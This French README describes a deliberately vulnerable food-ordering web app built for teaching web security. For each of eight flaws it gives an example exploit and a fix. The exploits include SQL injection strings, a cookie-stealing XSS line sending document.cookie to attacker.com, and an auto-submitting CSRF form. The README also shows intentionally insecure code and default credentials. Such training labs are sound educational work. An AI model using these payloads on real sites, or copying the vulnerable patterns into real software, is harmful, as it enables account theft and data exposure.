# 183_ACT_05_VulnerabilitesIllustrees

## Application de Commande de Produits Alimentaires avec Vulnérabilités Intentionnelles

⚠️ **ATTENTION**: Cette application contient des vulnérabilités de sécurité **INTENTIONNELLES** à des fins éducatives. **NE JAMAIS** utiliser ce code en production!

## Description

Cette mini-application web permet de commander des produits alimentaires et sert de terrain d'expérimentation pour analyser, reproduire et comprendre différentes vulnérabilités Web courantes. Elle est conçue comme un outil pédagogique pour l'apprentissage de la sécurité des applications web.

## Installation

```bash
npm install
npm start
```

L'application sera disponible sur `http://localhost:3000`

## Comptes de Test

- **Administrateur**: 
  - Username: `admin`
  - Password: `admin123`

- **Utilisateur**: 
  - Username: `user`
  - Password: `user123`

## Fonctionnalités

- 📋 Catalogue de produits alimentaires
- 🔍 Recherche de produits
- 🛒 Panier d'achat
- 👤 Authentification utilisateur
- 💬 Système d'avis clients
- 📦 Gestion des commandes
- 🔧 Panneau d'administration

## Vulnérabilités Implémentées

### 1. Injection SQL (SQL Injection)

**Localisation**: 
- Page de recherche (`/search`)
- Page de connexion (`/login`)
- Détails de produit (`/product/:id`)

**Description**: Les requêtes SQL utilisent la concaténation de chaînes sans paramétrage, permettant l'injection de code SQL arbitraire.

**Exemple d'exploitation (recherche)**:
```
Recherche: ' OR '1'='1
URL: /search?q=' OR '1'='1
```

**Exemple d'exploitation (login)**:
```
Username: admin' OR '1'='1
Password: anything
```

Ou:
```
Username: admin' --
Password: anything
```

**Code vulnérable**:
```javascript
const query = `SELECT * FROM products WHERE name LIKE '%${searchTerm}%'`;
```

**Correction recommandée**: Utiliser des requêtes paramétrées
```javascript
db.all("SELECT * FROM products WHERE name LIKE ?", [`%${searchTerm}%`], ...);
```

### 2. XSS (Cross-Site Scripting)

**Localisation**: Page de détails de produit avec avis (`/product/:id`)

**Description**: Les commentaires des utilisateurs sont affichés sans échappement HTML, permettant l'exécution de scripts malveillants.

**Exemple d'exploitation**:
```html
Commentaire: <script>alert('XSS')</script>
```

Ou plus dangereux:
```html
<script>document.location='http://attacker.com/steal?cookie='+document.cookie</script>
```

**Code vulnérable**:
```javascript
// server.js - pas de sanitisation
db.run("INSERT INTO reviews (..., comment) VALUES (..., ?)", [comment]);

// product-detail.ejs - affichage sans échappement
<%- review.comment %>
```

**Correction recommandée**: 
- Utiliser `<%= %>` au lieu de `<%- %>` pour échapper le HTML
- Implémenter une validation et sanitisation côté serveur

### 3. CSRF (Cross-Site Request Forgery)

**Localisation**: Processus de commande (`/checkout`)

**Description**: Aucun token CSRF n'est implémenté, permettant à un attaquant de forcer un utilisateur authentifié à passer une commande.

**Exemple d'exploitation**:
Un attaquant peut créer une page HTML malveillante:
```html
<form action="http://localhost:3000/checkout" method="POST" id="csrf">
</form>
<script>
  document.getElementById('csrf').submit();
</script>
```

**Correction recommandée**: 
- Implémenter des tokens CSRF (ex: `csurf` package)
- Vérifier le token à chaque requête sensible

### 4. IDOR (Insecure Direct Object Reference)

**Localisation**: Visualisation des commandes (`/order/:id`)

**Description**: Aucune vérification d'autorisation n'est effectuée. N'importe quel utilisateur peut voir n'importe quelle commande en modifiant l'ID dans l'URL.

**Exemple d'exploitation**:
```
User 1 crée une commande -> ID 1
User 2 peut accéder à /order/1 sans restriction
```

**Code vulnérable**:
```javascript
app.get('/order/:id', (req, res) => {
    // Pas de vérification si req.session.user.id === order.user_id
    db.get(`SELECT * FROM orders WHERE id = ?`, [orderId], ...);
});
```

**Correction recommandée**:
```javascript
app.get('/order/:id', (req, res) => {
    if (!req.session.user) return res.redirect('/login');
    db.get(`SELECT * FROM orders WHERE id = ? AND user_id = ?`, 
           [orderId, req.session.user.id], ...);
});
```

### 5. Authentification Faible

**Problèmes multiples**:

#### a) Mots de passe en clair
**Localisation**: Toute la base de données

**Description**: Les mots de passe sont stockés en texte clair dans la base de données.

**Correction recommandée**: Utiliser bcrypt ou Argon2
```javascript
const bcrypt = require('bcrypt');
const hash = await bcrypt.hash(password, 10);
```

#### b) Credentials par défaut
**Localisation**: Initialisation de la base de données

**Description**: L'application crée automatiquement un compte admin avec des identifiants connus.

**Correction recommandée**: 
- Ne pas créer de comptes par défaut
- Forcer le changement de mot de passe lors de la première connexion

#### c) Pas de protection contre le brute force
**Description**: Aucune limite de tentatives de connexion

**Correction recommandée**: 
- Implémenter un rate limiting
- Ajouter un captcha après plusieurs échecs
- Verrouiller temporairement les comptes

### 6. Gestion de Session Non Sécurisée

**Problèmes**:

#### a) Secret faible
```javascript
secret: 'weak-secret-123'
```

#### b) Cookies non sécurisés
```javascript
cookie: { 
    secure: false,      // Pas HTTPS only
    httpOnly: false     // Accessible via JavaScript
}
```

**Correction recommandée**:
```javascript
app.use(session({
    secret: process.env.SESSION_SECRET, // Variable d'environnement
    resave: false,
    saveUninitialized: false,
    cookie: { 
        secure: true,      // HTTPS only
        httpOnly: true,    // Pas accessible via JS
        maxAge: 3600000    // Expiration
    }
}));
```

### 7. Absence de Validation d'Entrée

**Description**: Les entrées utilisateur ne sont pas validées côté serveur

**Exemples**:
- Quantités négatives dans le panier
- IDs non numériques
- Emails invalides

**Correction recommandée**: Utiliser un validateur comme `express-validator`

### 8. Divulgation d'Information

**Localisation**: 
- Messages d'erreur verbeux
- Panneau admin montrant les mots de passe
- Traces de stack exposées

**Exemple**:
```javascript
res.status(500).send('Error searching products: ' + err.message);
```

**Correction recommandée**: Retourner des messages génériques en production

## Architecture

```
├── server.js              # Serveur Express principal avec toutes les routes
├── views/                 # Templates EJS
│   ├── index.ejs         # Page d'accueil
│   ├── products.ejs      # Liste des produits
│   ├── product-detail.ejs# Détails + avis (XSS)
│   ├── login.ejs         # Connexion (SQL Injection)
│   ├── register.ejs      # Inscription
│   ├── cart.ejs          # Panier (CSRF)
│   ├── order-detail.ejs  # Détails commande (IDOR)
│   └── admin.ejs         # Panneau admin
├── public/
│   ├── css/
│   │   └── style.css     # Styles CSS
│   └── images/           # Images des produits
└── food_ordering.db      # Base de données SQLite (créée au premier lancement)
```

## Objectifs Pédagogiques

Cette application permet d'apprendre:

1. **Identification**: Reconnaître les vulnérabilités dans le code
2. **Exploitation**: Tester les exploits dans un environnement contrôlé
3. **Compréhension**: Comprendre l'impact de chaque vulnérabilité
4. **Correction**: Apprendre les bonnes pratiques pour corriger ces failles

## Ressources Complémentaires

- [OWASP Top 10](https://owasp.org/www-project-top-ten/)
- [OWASP Cheat Sheet Series](https://cheatsheetseries.owasp.org/)
- [PortSwigger Web Security Academy](https://portswigger.net/web-security)

## Avertissements

- ⚠️ Cette application est **UNIQUEMENT** à des fins éducatives
- ⚠️ Ne **JAMAIS** déployer en production
- ⚠️ Ne **JAMAIS** utiliser ce code comme base pour une vraie application
- ⚠️ Utiliser **UNIQUEMENT** dans un environnement isolé/local
- ⚠️ Ne **JAMAIS** tester ces techniques sur des systèmes réels sans autorisation

## Licence

Ce projet est destiné à l'éducation uniquement.
